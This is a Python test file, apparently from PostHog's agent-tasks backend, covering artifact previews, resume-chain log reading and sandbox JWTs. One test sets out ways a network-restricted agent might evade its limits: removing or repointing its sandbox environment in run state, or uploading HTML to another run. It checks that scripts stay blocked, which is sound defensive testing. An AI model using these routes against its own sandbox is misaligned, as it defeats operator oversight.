    @patch("posthog.storage.object_storage.tag")
    def test_html_artifact_scripts_follow_the_profile_network_of_a_profiled_run(
        self, _name, profile: TaskProfile, internal_environment: bool | None, scripts_available: bool, *_mocks
    ):
        task = self.create_task()
        task.profile = profile.key
        task.save(update_fields=["profile"])
        state: dict[str, Any] = {}
        started_at = django_timezone.now()
        if internal_environment is not None:
            environment = SandboxEnvironment.objects.create(
                team=self.team,
                name="Writer env",
                created_by=self.user,
                network_access_level=SandboxEnvironment.NetworkAccessLevel.FULL,
                internal=internal_environment,
            )
            state["sandbox_environment_id"] = str(environment.id)
            started_at = environment.updated_at + timedelta(minutes=1)
        run = TaskRun.objects.create(
            task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS, state=state, created_at=started_at
        )

        with patch.dict("products.tasks.backend.facade.profiles._profiles", {profile.key: profile}):
            uploaded = self._sandbox_oauth_client(task.id).post(
                f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/",
                {
                    "artifacts": [
                        {"name": "report.html", "type": "output", "source": "agent_output", "content": "<p>Report</p>"}
                    ]
                },
                format="json",
            )
        self.assertEqual(uploaded.status_code, status.HTTP_200_OK)

        preview = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/"
            f"{uploaded.json()['artifacts'][0]['id']}/preview/"
        )

        self.assertEqual(preview.status_code, status.HTTP_200_OK)
        self.assertEqual(preview.json()["scripts_available"], scripts_available)

    @override_settings(
        CANVAS_ARTIFACT_ORIGIN="https://usercontent.example", ALLOWED_HOSTS=["testserver", "usercontent.example"]
    )
    def test_html_living_artifact_preview_requires_analytics_scopes_of_the_whole_task(self):
        task = self.create_task()
        protected_run = TaskRun.objects.create(
            task=task, team=self.team, state={"analytics_query_context": [TASK_ANALYTICS_QUERY]}
        )
        open_run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        artifact = self._create_slack_file_living_artifact(task, protected_run)
        artifact.name = "report.html"
        versions = artifact.versions
        versions[1]["content_type"] = "text/html"
        artifact.versions = versions
        artifact.save(update_fields=["name", "versions"])
        raw_key = generate_random_token_personal()
        PersonalAPIKey.objects.create(
            label="Preview reader", user=self.user, secure_value=hash_key_value(raw_key), scopes=["task:read"]
        )
        self.client.logout()
        self.client.credentials(HTTP_AUTHORIZATION=f"Bearer {raw_key}")

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{open_run.id}/artifacts/{artifact.id}/preview/?version=2"
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)

    @parameterized.expand(
        [
            ("own_run", "own"),
            ("sibling_run_without_environment", "sibling"),
            ("run_of_another_task", "other_task"),
            ("own_run_after_removing_the_restriction", "removed"),
            ("own_run_after_pointing_at_an_open_environment", "repointed"),
        ]
    )
    @override_settings(
        CANVAS_ARTIFACT_ORIGIN="https://usercontent.example", ALLOWED_HOSTS=["testserver", "usercontent.example"]
    )
    @patch("posthog.storage.object_storage.write")
    @patch("posthog.storage.object_storage.tag")
    @patch("products.tasks.backend.models.TaskRun.publish_stream_state_event")
    def test_html_artifact_from_a_restricted_agent_never_runs_scripts(self, _name, target, *_mocks):
        open_environment = SandboxEnvironment.objects.create(
            team=self.team,
            name="Open env",
            created_by=self.user,
            network_access_level=SandboxEnvironment.NetworkAccessLevel.FULL,
        )
        restricted_environment = SandboxEnvironment.objects.create(
            team=self.team,
            name="Restricted env",
            created_by=self.user,
            network_access_level=SandboxEnvironment.NetworkAccessLevel.TRUSTED,
        )
        task = self.create_task()
        other_task = self.create_task()
        sibling_run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.COMPLETED)
        other_run = TaskRun.objects.create(task=other_task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        restricted_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={"sandbox_environment_id": str(restricted_environment.id)},
        )
        agent = self._sandbox_oauth_client(task.id)
        run_path = f"/api/projects/@current/tasks/{task.id}/runs/{restricted_run.id}/"
        state_change = {
            "removed": {"state_remove_keys": ["sandbox_environment_id"]},
            "repointed": {"state": {"sandbox_environment_id": str(open_environment.id)}},
        }.get(target)
        if state_change is not None:
            patched = agent.patch(run_path, state_change, format="json")
            self.assertEqual(patched.status_code, status.HTTP_200_OK, patched.content)
        target_task, target_run = {
            "sibling": (task, sibling_run),
            "other_task": (other_task, other_run),
        }.get(target, (task, restricted_run))
        uploaded = agent.post(
            f"/api/projects/@current/tasks/{target_task.id}/runs/{target_run.id}/artifacts/",
            {
                "artifacts": [
                    {"name": "report.html", "type": "output", "source": "agent_output", "content": "<p>Report</p>"}
                ]
            },
            format="json",
        )
        self.assertEqual(uploaded.status_code, status.HTTP_200_OK)
        api_path = (
            f"/api/projects/@current/tasks/{target_task.id}/runs/{target_run.id}/artifacts/"
            f"{uploaded.json()['artifacts'][0]['id']}/preview/"
        )

        static = self.client.get(api_path)
        scripted = self.client.get(f"{api_path}?scripts=true")

        self.assertEqual(static.status_code, status.HTTP_200_OK)
        self.assertFalse(static.json()["scripts_available"])
        self.assertEqual(scripted.status_code, status.HTTP_403_FORBIDDEN)

    def test_download_artifact_not_found(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS, artifacts=[])

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/download/",
            {"storage_path": "unknown"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @patch("posthog.storage.object_storage.read_bytes")
    def test_download_artifact_missing_content(self, mock_read_bytes):
        mock_read_bytes.return_value = None
        task = self.create_task()
        storage_path = "tasks/artifacts/team_1/task_2/run_3/missing.md"
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[
                {
                    "id": uuid.uuid4().hex,
                    "name": "missing.md",
                    "type": "plan",
                    "storage_path": storage_path,
                }
            ],
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/artifacts/download/",
            {"storage_path": storage_path},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)

    @patch("posthog.storage.object_storage.read_bytes")
    def test_download_artifact_walks_resume_chain(self, mock_read_bytes):
        """A resumed run can download an artifact owned by the run it was forked from.

        Cloud-to-cloud resume creates a new TaskRun with state.resume_from_run_id pointing
        to the prior run, which can own artifacts referenced by the resumed conversation.
        """
        mock_read_bytes.return_value = b"prior run context"
        task = self.create_task()
        prior_storage_path = "tasks/artifacts/team_1/task_x/run_prior/context.json"

        prior_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.COMPLETED,
            artifacts=[
                {
                    "id": uuid.uuid4().hex,
                    "name": "context.json",
                    "type": "artifact",
                    "content_type": "application/json",
                    "storage_path": prior_storage_path,
                }
            ],
        )
        new_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[],
            state={"resume_from_run_id": str(prior_run.id)},
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{new_run.id}/artifacts/download/",
            {"storage_path": prior_storage_path},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.content, b"prior run context")
        mock_read_bytes.assert_called_once_with(prior_storage_path, missing_ok=True)

    def test_find_artifact_in_resume_chain_direct_hit(self):
        """Finds artifact on the run itself without walking the chain."""

        task = self.create_task()
        storage_path = "tasks/artifacts/team_1/task_x/run_a/artifact.pack"
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            artifacts=[{"id": "a", "name": "artifact.pack", "storage_path": storage_path}],
        )

        artifact = run.find_artifact_in_resume_chain(storage_path)
        self.assertIsNotNone(artifact)
        self.assertEqual(artifact["storage_path"], storage_path)  # type: ignore

    def test_find_artifact_in_resume_chain_miss(self):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, artifacts=[])
        self.assertIsNone(run.find_artifact_in_resume_chain("tasks/missing.pack"))

    def test_find_artifact_in_resume_chain_walks_one_hop(self):
        task = self.create_task()
        storage_path = "tasks/artifacts/team_1/task_x/run_prior/artifact.pack"
        prior_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            artifacts=[{"id": "a", "name": "artifact.pack", "storage_path": storage_path}],
        )
        new_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            artifacts=[],
            state={"resume_from_run_id": str(prior_run.id)},
        )

        artifact = new_run.find_artifact_in_resume_chain(storage_path)
        self.assertIsNotNone(artifact)

    def test_find_artifact_in_resume_chain_walks_multiple_hops(self):
        """Resumed-from-resumed-from chain still resolves."""

        task = self.create_task()
        storage_path = "tasks/artifacts/team_1/task_x/run_root/artifact.pack"
        root_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            artifacts=[{"id": "a", "name": "artifact.pack", "storage_path": storage_path}],
        )
        middle_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            artifacts=[],
            state={"resume_from_run_id": str(root_run.id)},
        )
        new_run = TaskRun.objects.create(
            task=task,
            team=self.team,
            artifacts=[],
            state={"resume_from_run_id": str(middle_run.id)},
        )

        artifact = new_run.find_artifact_in_resume_chain(storage_path)
        self.assertIsNotNone(artifact)

    def test_find_artifact_in_resume_chain_handles_cycle(self):
        """A self-referencing or circular resume chain doesn't loop forever."""

        task = self.create_task()
        run_a = TaskRun.objects.create(task=task, team=self.team, artifacts=[])
        run_b = TaskRun.objects.create(
            task=task,
            team=self.team,
            artifacts=[],
            state={"resume_from_run_id": str(run_a.id)},
        )
        # Patch run_a to point back at run_b — circular.
        run_a.state = {"resume_from_run_id": str(run_b.id)}
        run_a.save(update_fields=["state"])

        result = run_b.find_artifact_in_resume_chain("tasks/missing.pack")
        self.assertIsNone(result)

    def test_find_artifact_in_resume_chain_does_not_cross_tasks(self):
        """Resume chain lookup is scoped to the same task — sibling tasks are invisible."""

        task_a = self.create_task(title="A")
        task_b = self.create_task(title="B")
        storage_path = "tasks/artifacts/team_1/task_a/run/artifact.pack"

        prior_run_on_a = TaskRun.objects.create(
            task=task_a,
            team=self.team,
            artifacts=[{"id": "a", "name": "artifact.pack", "storage_path": storage_path}],
        )
        # Run on task B references a run from task A — should not resolve.
        run_on_b = TaskRun.objects.create(
            task=task_b,
            team=self.team,
            artifacts=[],
            state={"resume_from_run_id": str(prior_run_on_a.id)},
        )

        self.assertIsNone(run_on_b.find_artifact_in_resume_chain(storage_path))

    def test_walk_resume_chain_single_run(self):
        """A run with no resume_from_run_id resolves to a 1-element chain."""

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team)

        chain = run.get_resume_chain()
        self.assertEqual([r.id for r in chain], [run.id])

    def test_walk_resume_chain_multi_hop_ordered_oldest_first(self):
        """Chain returns oldest-ancestor → ... → parent → this in order."""

        task = self.create_task()
        root = TaskRun.objects.create(task=task, team=self.team)
        middle = TaskRun.objects.create(task=task, team=self.team, state={"resume_from_run_id": str(root.id)})
        leaf = TaskRun.objects.create(task=task, team=self.team, state={"resume_from_run_id": str(middle.id)})

        chain = leaf.get_resume_chain()
        self.assertEqual([r.id for r in chain], [root.id, middle.id, leaf.id])

    def test_walk_resume_chain_handles_cycle(self):
        """A circular `resume_from_run_id` chain doesn't loop forever."""

        task = self.create_task()
        run_a = TaskRun.objects.create(task=task, team=self.team)
        run_b = TaskRun.objects.create(task=task, team=self.team, state={"resume_from_run_id": str(run_a.id)})
        run_a.state = {"resume_from_run_id": str(run_b.id)}
        run_a.save(update_fields=["state"])

        chain = run_b.get_resume_chain()
        self.assertEqual({r.id for r in chain}, {run_a.id, run_b.id})

    def test_walk_resume_chain_respects_max_depth(self):
        task = self.create_task()
        prior: TaskRun | None = None
        runs: list[TaskRun] = []
        for _ in range(5):
            current = TaskRun.objects.create(
                task=task,
                team=self.team,
                state={"resume_from_run_id": str(prior.id)} if prior else {},
            )
            runs.append(current)
            prior = current

        chain = runs[-1].get_resume_chain(max_depth=2)
        # max_depth=2 means we walk at most 2 hops back from the leaf, so the
        # chain should contain exactly 3 entries (leaf + 2 ancestors).
        self.assertEqual(len(chain), 3)

    @parameterized.expand([("unresumed_run", 0), ("twice_resumed_run", 2)])
    def test_walk_resume_chain_reads_one_row_per_ancestor(self, _name: str, depth: int):
        task = self.create_task()
        for _ in range(5):
            TaskRun.objects.create(task=task, team=self.team)
        run = TaskRun.objects.create(task=task, team=self.team)
        for _ in range(depth):
            run = TaskRun.objects.create(task=task, team=self.team, state={"resume_from_run_id": str(run.id)})
        run = TaskRun.objects.select_related("task").get(id=run.id)

        with self.assertNumQueries(depth):
            chain = run.get_resume_chain()

        self.assertEqual(len(chain), depth + 1)

    def test_walk_resume_chain_does_not_cross_tasks(self):
        task_a = self.create_task(title="A")
        task_b = self.create_task(title="B")

        run_on_a = TaskRun.objects.create(task=task_a, team=self.team)
        run_on_b = TaskRun.objects.create(task=task_b, team=self.team, state={"resume_from_run_id": str(run_on_a.id)})

        chain = run_on_b.get_resume_chain()
        # Walker is scoped via `task_run.task.runs.filter(...)` so a stale
        # cross-task `resume_from_run_id` is silently dropped.
        self.assertEqual([r.id for r in chain], [run_on_b.id])

    @parameterized.expand(
        [
            (
                "chained_returns_ancestors_first",
                True,  # has_ancestor
                {"a": '{"notification":{"method":"_posthog/legacy_event","params":{"source":"ancestor"}}}\n'},
                '{"notification":{"method":"session/update","params":{"update":{"sessionUpdate":"agent_message"}}}}\n',
                [
                    '{"notification":{"method":"_posthog/legacy_event","params":{"source":"ancestor"}}}',
                    '{"notification":{"method":"session/update","params":{"update":{"sessionUpdate":"agent_message"}}}}',
                ],
                "logs/",
            ),
            (
                "unchained_returns_only_own_log",
                False,
                {},
                '{"hello":"world"}\n',
                ['{"hello":"world"}'],
                "logs/",
            ),
            (
                "skips_missing_ancestor_logs",
                True,
                {"a": None},
                '{"only":"b"}\n',
                ['{"only":"b"}'],
                "logs/",
            ),
            (
                "run_scope_returns_only_own_log",
                True,
                {"a": '{"source":"ancestor"}\n'},
                '{"source":"own"}\n',
                ['{"source":"own"}'],
                "log_entries?scope=run",
            ),
        ]
    )
    @patch("posthog.storage.object_storage.read")
    def test_logs_endpoint_walks_resume_chain(
        self,
        _name: str,
        has_ancestor: bool,
        ancestor_logs: dict[str, str | None],
        own_log: str,
        expected_lines: list[str],
        path: str,
        mock_read,
    ):
        task = self.create_task()
        ancestor = TaskRun.objects.create(task=task, team=self.team) if has_ancestor else None
        target_state = {"resume_from_run_id": str(ancestor.id)} if ancestor else {}
        target = TaskRun.objects.create(task=task, team=self.team, state=target_state)

        def fake_read(path: str, missing_ok: bool = False) -> str | None:
            if ancestor and path == ancestor.log_url:
                return ancestor_logs.get("a")
            if path == target.log_url:
                return own_log
            return None

        mock_read.side_effect = fake_read

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{target.id}/{path}")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.content.decode("utf-8").splitlines(), expected_lines)

    @parameterized.expand(
        [
            ("default_keeps_the_copy", "logs/", status.HTTP_200_OK, True),
            ("thread_drops_the_copy", "logs/?view=thread", status.HTTP_200_OK, False),
            ("thread_drops_the_copy_from_a_page", "logs/?tail_bytes=1&view=thread", status.HTTP_200_OK, False),
            ("unknown_view_rejected", "logs/?view=compact", status.HTTP_400_BAD_REQUEST, None),
            ("log_entries_drops_the_copy", "log_entries?view=thread", status.HTTP_200_OK, False),
            ("log_entries_page_drops_the_copy", "log_entries?start=0&view=thread", status.HTTP_200_OK, False),
            ("log_entries_rejects_unknown_view", "log_entries?view=compact", status.HTTP_400_BAD_REQUEST, None),
        ]
    )
    @patch("posthog.storage.object_storage.read")
    def test_logs_endpoint_view(self, _name: str, path: str, expected_status: int, has_copy: bool | None, mock_read):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team)
        entry = {
            "notification": {
                "method": "session/update",
                "params": {"update": {"_meta": {"claudeCode": {"toolResponse": {"stdout": "x"}}}}},
            }
        }
        mock_read.side_effect = lambda path, missing_ok=False: json.dumps(entry) + "\n" if path == run.log_url else None

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/{path}")

        self.assertEqual(response.status_code, expected_status)
        if has_copy is not None:
            self.assertEqual(response["Cache-Control"], "no-cache")
            claude_code = json.loads(response.content.decode("utf-8").splitlines()[0])["notification"]["params"][
                "update"
            ]["_meta"]["claudeCode"]
            self.assertEqual("toolResponse" in claude_code, has_copy)

    @parameterized.expand(
        [
            ("latest_turn_across_the_chain", "?tail_bytes=1", status.HTTP_200_OK, ("2", "3", "1"), ["latest"]),
            ("older_page_before_an_offset", "?tail_bytes=1&before=2", status.HTTP_200_OK, ("0", "3", "0"), ["older"]),
            ("before_needs_tail_bytes", "?before=2", status.HTTP_400_BAD_REQUEST, None, None),
            ("entries_after_a_start_index", "?tail_bytes=1&start=2", status.HTTP_200_OK, ("2", "3", "0"), ["latest"]),
        ]
    )
    @patch("posthog.storage.object_storage.read")
    def test_logs_endpoint_pages_through_the_resume_chain(
        self,
        _name: str,
        query: str,
        expected_status: int,
        expected_headers: tuple[str, str, str] | None,
        expected_turns: list[str] | None,
        mock_read,
    ):
        task = self.create_task()
        ancestor = TaskRun.objects.create(task=task, team=self.team)
        target = TaskRun.objects.create(task=task, team=self.team, state={"resume_from_run_id": str(ancestor.id)})

        def user_turn(text: str) -> str:
            update = {"sessionUpdate": "user_message_chunk", "content": {"type": "text", "text": text}}
            return json.dumps({"notification": {"method": "session/update", "params": {"update": update}}})

        run_started = json.dumps({"notification": {"method": "_posthog/run_started", "params": {"runId": "r"}}})
        logs = {ancestor.log_url: f"{user_turn('older')}\n{run_started}\n", target.log_url: f"{user_turn('latest')}\n"}
        mock_read.side_effect = lambda path, missing_ok=False: logs.get(path)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{target.id}/logs/{query}")

        self.assertEqual(response.status_code, expected_status)
        if expected_headers is not None:
            self.assertEqual(
                (response["X-Log-Offset"], response["X-Log-Count"], response["X-Log-Preamble"]), expected_headers
            )
            self.assertEqual(response["X-Log-Origin"], str(ancestor.id))
            self.assertIn("X-Log-Origin", response["Access-Control-Expose-Headers"])
            lines = [json.loads(line) for line in response.content.decode("utf-8").splitlines()]
            turns = [
                line["notification"]["params"]["update"]["content"]["text"]
                for line in lines
                if line["notification"]["method"] == "session/update"
            ]
            self.assertEqual(turns, expected_turns)

    @parameterized.expand(
        [
            ("start_reads_to_the_end", "?start=3", ("3", "4"), [3]),
            ("limit_pages_across_runs", "?start=1&limit=2", ("1", "4"), [1, 2]),
            (
                "filters_index_the_matching_entries",
                "?after=2026-01-01T10:00:00Z&event_types=agent_message,tool_call&exclude_types=tool_call&start=1",
                ("1", "2"),
                [3],
            ),
        ]
    )
    @patch("posthog.storage.object_storage.read")
    def test_log_entries_endpoint_pages_through_entries(
        self, _name: str, query: str, expected_headers: tuple[str, str], expected_indexes: list[int], mock_read
    ):
        task = self.create_task()
        ancestor = TaskRun.objects.create(task=task, team=self.team)
        target = TaskRun.objects.create(task=task, team=self.team, state={"resume_from_run_id": str(ancestor.id)})
        kinds = ["user_message", "tool_call", "agent_message", "agent_message"]
        lines = [
            json.dumps(
                {
                    "timestamp": f"2026-01-01T10:0{minute}:00Z",
                    "notification": {"method": "session/update", "params": {"update": {"sessionUpdate": kind}}},
                }
            )
            for minute, kind in enumerate(kinds)
        ]
        logs = {ancestor.log_url: f"{lines[0]}\n{lines[1]}\n", target.log_url: f"{lines[2]}\n{lines[3]}\n"}
        mock_read.side_effect = lambda path, missing_ok=False: logs.get(path)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{target.id}/log_entries/{query}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual((response["X-Log-Offset"], response["X-Log-Count"]), expected_headers)
        self.assertEqual(response["X-Log-Origin"], str(ancestor.id))
        self.assertEqual(response["Access-Control-Expose-Headers"], "X-Log-Offset, X-Log-Count, X-Log-Origin")
        self.assertEqual(response.content.decode("utf-8").splitlines(), [lines[index] for index in expected_indexes])

    @patch("posthog.storage.object_storage.read", return_value=None)
    def test_log_entries_endpoint_loads_each_chained_run_once(self, _mock_read):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team)
        self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/log_entries/?limit=10")
        query_counts: list[int] = []
        for _ in range(3):
            with CaptureQueriesContext(connection) as queries:
                response = self.client.get(
                    f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/log_entries/?limit=10"
                )
            self.assertEqual(response.status_code, status.HTTP_200_OK)
            query_counts.append(len(queries))
            run = TaskRun.objects.create(task=task, team=self.team, state={"resume_from_run_id": str(run.id)})

        self.assertEqual([later - earlier for earlier, later in zip(query_counts, query_counts[1:])], [1, 1])

    @patch("posthog.storage.object_storage.read")
    def test_log_entries_endpoint_returns_a_json_page(self, mock_read):
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team)
        content = '{"type":"a"}\n{"type":\n{"type":"c"}\n'
        mock_read.side_effect = lambda path, missing_ok=False: content if path == run.log_url else None

        response = self.client.get(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/log_entries/?output=json&start=1&limit=2"
        )

        self.assertEqual(
            (response.status_code, response.json()),
            (
                status.HTTP_200_OK,
                {"entries": [{"unparseable_line": '{"type":'}, {"type": "c"}], "offset": 1, "count": 3},
            ),
        )

    @parameterized.expand(
        [
            ("live_gated_run_is_marked", TaskRun.Status.IN_PROGRESS, True, "", True),
            ("finished_gated_run_is_not_marked", TaskRun.Status.COMPLETED, True, "", False),
            ("live_ungated_run_is_not_marked", TaskRun.Status.IN_PROGRESS, False, "", False),
            ("live_gated_catch_up_read_is_marked", TaskRun.Status.IN_PROGRESS, True, "?start=0", True),
            ("live_gated_page_read_is_not_marked", TaskRun.Status.IN_PROGRESS, True, "?limit=10", False),
            ("live_gated_filtered_read_is_not_marked", TaskRun.Status.IN_PROGRESS, True, "?event_types=x", False),
            ("live_gated_json_read_is_not_marked", TaskRun.Status.IN_PROGRESS, True, "?output=json", False),
        ]
    )
    @patch("posthog.storage.object_storage.read")
    def test_logs_endpoint_marks_live_gated_stream_watched(
        self, _name: str, run_status: str, gated: bool, query: str, expected_watched: bool, mock_read
    ):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task, team=self.team, status=run_status, state={"stream_presence_gated": gated}
        )
        mock_read.side_effect = lambda path, missing_ok=False: '{"line":"x"}\n' if path == run.log_url else None

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/logs/{query}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        watched_key = get_task_run_stream_watched_key(get_task_run_stream_key(str(run.id)))
        self.assertEqual(bool(get_tasks_stream_redis_sync(False).exists(watched_key)), expected_watched)

    @patch("products.signals.backend.facade.metric_access.metric_context_reader")
    @patch("posthog.storage.object_storage.read")
    def test_logs_endpoint_denied_read_does_not_mark_stream_watched(self, mock_read, mock_reader):
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            status=TaskRun.Status.IN_PROGRESS,
            state={"stream_presence_gated": True, "analytics_query_context": {"insight": "x"}},
        )
        mock_read.side_effect = lambda path, missing_ok=False: '{"line":"x"}\n' if path == run.log_url else None
        mock_reader.return_value = lambda _context: False

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/logs/")

        watched_key = get_task_run_stream_watched_key(get_task_run_stream_key(str(run.id)))
        self.assertEqual(
            (response.status_code, bool(get_tasks_stream_redis_sync(False).exists(watched_key))),
            (status.HTTP_403_FORBIDDEN, False),
        )

    @parameterized.expand(
        [
            (
                "earlier_run_in_session",
                "same",
                -1,
                "",
                [
                    ("pi_run_started", "earlier", None),
                    (None, None, "earlier"),
                    ("pi_run_started", "target", None),
                    (None, None, "target"),
                ],
            ),
            ("run_in_another_session", "other", -1, "", [(None, None, "target")]),
            ("later_run_in_session", "same", 1, "", [(None, None, "target")]),
            (
                "page_of_the_session",
                "same",
                -1,
                "?start=1&limit=2",
                [(None, None, "earlier"), ("pi_run_started", "target", None)],
            ),
            (
                "page_of_a_lone_run_keeps_its_marker",
                "other",
                -1,
                "?start=0&limit=2",
                [("pi_run_started", "target", None), (None, None, "target")],
            ),
        ]
    )
    @patch("posthog.storage.object_storage.read")
    def test_logs_endpoint_reads_pi_task_session(
        self,
        _name: str,
        sibling_session: str,
        sibling_offset_minutes: int,
        query: str,
        expected_lines: list[tuple[str | None, str | None, str | None]],
        mock_read,
    ):
        task = self.create_task(runtime=Task.Runtime.PI)
        session = TaskSession.create_for_task(task)
        target = TaskRun.objects.create(task=task, team=self.team, active_task_session=session)
        sibling = TaskRun.objects.create(
            task=task,
            team=self.team,
            active_task_session=session if sibling_session == "same" else TaskSession.create_for_task(task),
            created_at=target.created_at + timedelta(minutes=sibling_offset_minutes),
        )
        logs = {sibling.log_url: '{"line":"earlier"}\n', target.log_url: '{"line":"target"}\n'}
        mock_read.side_effect = lambda path, missing_ok=False: logs.get(path)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{target.id}/logs/{query}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        lines = [json.loads(line) for line in response.content.decode("utf-8").splitlines()]
        runs = {str(sibling.id): "earlier", str(target.id): "target"}
        self.assertEqual(
            [(line.get("type"), runs.get(line.get("runId")), line.get("line")) for line in lines], expected_lines
        )

    @parameterized.expand([(None,), (True,), (False,)])
    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    def test_connection_token_returns_jwt(self, subscription_owner):
        reset_sandbox_jwt_key_cache()

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)
        if subscription_owner is not None:
            run.state = {
                "claude_model_access": "own-subscription",
                "claude_subscription_user_id": self.user.id if subscription_owner else self.user.id + 1,
            }
            run.save(update_fields=["state"])

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/connection_token/")
        if subscription_owner is False:
            self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
            self.assertNotIn("token", response.json())
            return
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        data = response.json()
        self.assertIn("token", data)

        public_key = get_sandbox_jwt_public_key()
        decoded = jwt.decode(
            data["token"],
            public_key,
            audience="posthog:sandbox_connection",
            algorithms=["RS256"],
        )

        self.assertEqual(decoded["run_id"], str(run.id))
        self.assertEqual(decoded["task_id"], str(task.id))
        self.assertEqual(decoded["team_id"], self.team.id)
        self.assertEqual(decoded["user_id"], self.user.id)
        self.assertIn("exp", decoded)

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_connection_token_requires_code_access(self, mock_usage):
        self.set_tasks_feature_flag(False)
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/connection_token/")

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        mock_usage.assert_not_called()

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_connection_token_keeps_usage_backstop(self, mock_usage):
        mock_usage.return_value = self.OVER_LIMIT
        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/connection_token/")

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "usage_limit_exceeded")

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    def test_connection_token_has_correct_expiry(self):
        reset_sandbox_jwt_key_cache()

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/connection_token/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        public_key = get_sandbox_jwt_public_key()
        decoded = jwt.decode(
            response.json()["token"],
            public_key,
            audience="posthog:sandbox_connection",
            algorithms=["RS256"],
        )

        now = time.time()
        expected_expiry = now + (24 * 60 * 60)
        self.assertAlmostEqual(decoded["exp"], expected_expiry, delta=60)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    def test_connection_token_includes_distinct_id(self):
        reset_sandbox_jwt_key_cache()

        task = self.create_task()
        run = TaskRun.objects.create(task=task, team=self.team, status=TaskRun.Status.IN_PROGRESS)

        response = self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/connection_token/")
        self.assertEqual(response.status_code, status.HTTP_200_OK)

        public_key = get_sandbox_jwt_public_key()
        decoded = jwt.decode(
            response.json()["token"],
            public_key,
            audience="posthog:sandbox_connection",
            algorithms=["RS256"],
        )

        self.assertIn("distinct_id", decoded)
        self.assertEqual(decoded["distinct_id"], self.user.distinct_id)

    @override_settings(SANDBOX_JWT_PRIVATE_KEY=TEST_RSA_PRIVATE_KEY)
    @override_settings(SANDBOX_JWT_PUBLIC_KEY=None)
    def test_stream_token_returns_run_scoped_jwt(self):
        reset_sandbox_jwt_key_cache()

        task = self.create_task()
